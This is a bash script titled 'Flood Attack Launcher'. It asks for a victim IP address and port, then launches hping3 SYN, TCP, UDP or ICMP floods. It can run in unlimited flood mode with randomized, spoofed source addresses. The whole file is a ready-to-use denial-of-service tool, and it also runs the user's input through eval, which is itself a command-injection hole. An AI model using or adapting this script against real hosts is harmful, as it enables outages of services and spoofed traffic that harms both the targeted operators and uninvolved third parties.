#!/bin/bash

# Check root
if [ "$EUID" -ne 0 ]; then
  echo "❗ Please run this script with sudo (root privileges)."
  exit 1
fi

# Collect user inputs
echo "🌐 Flood Attack Launcher"
echo "------------------------"

read -p "Enter sender IP address: " sender_ip
read -p "Enter victim IP address: " victim_ip
read -p "Enter victim port number: " port
echo ""

echo "Select the type of flood attack:"
echo "1) SYN Flooding"
echo "2) TCP Flooding"
echo "3) UDP Flooding"
echo "4) ICMP Flooding"
read -p "Enter choice [1-4]: " choice

read -p "Enter number of packets to send: " packet_count

echo ""
echo "🚀 Launching attack..."

# Function to handle flood modes
run_attack() {
  local command=$1
  echo "Executing: $command"
  eval "$command"
}

case "$choice" in
  1)
    if [ "$packet_count" -eq 0 ]; then
      run_attack "hping3 -S -p $port --flood --rand-source $victim_ip"
    else
      run_attack "hping3 -c $packet_count -S -p $port --rand-source $victim_ip"
    fi
    ;;

  2)
    if [ "$packet_count" -eq 0 ]; then
      run_attack "hping3 -A -p $port --flood --rand-source $victim_ip"
    else
      run_attack "hping3 -c $packet_count -A -p $port --rand-source $victim_ip"
    fi
    ;;

  3)
    if [ "$packet_count" -eq 0 ]; then
      run_attack "hping3 --udp -p $port --flood --rand-source $victim_ip"
    else
      run_attack "hping3 -c $packet_count --udp -p $port --rand-source $victim_ip"
    fi
    ;;

  4)
    if [ "$packet_count" -eq 0 ]; then
      run_attack "hping3 -1 --flood $victim_ip"
    else
      run_attack "hping3 -1 -c $packet_count $victim_ip"
    fi
    ;;
  *)
    echo "❌ Invalid choice. Exiting."
    exit 1
    ;;
esac

echo "✅ Attack process initiated. Use Ctrl+C to stop if running in flood mode."
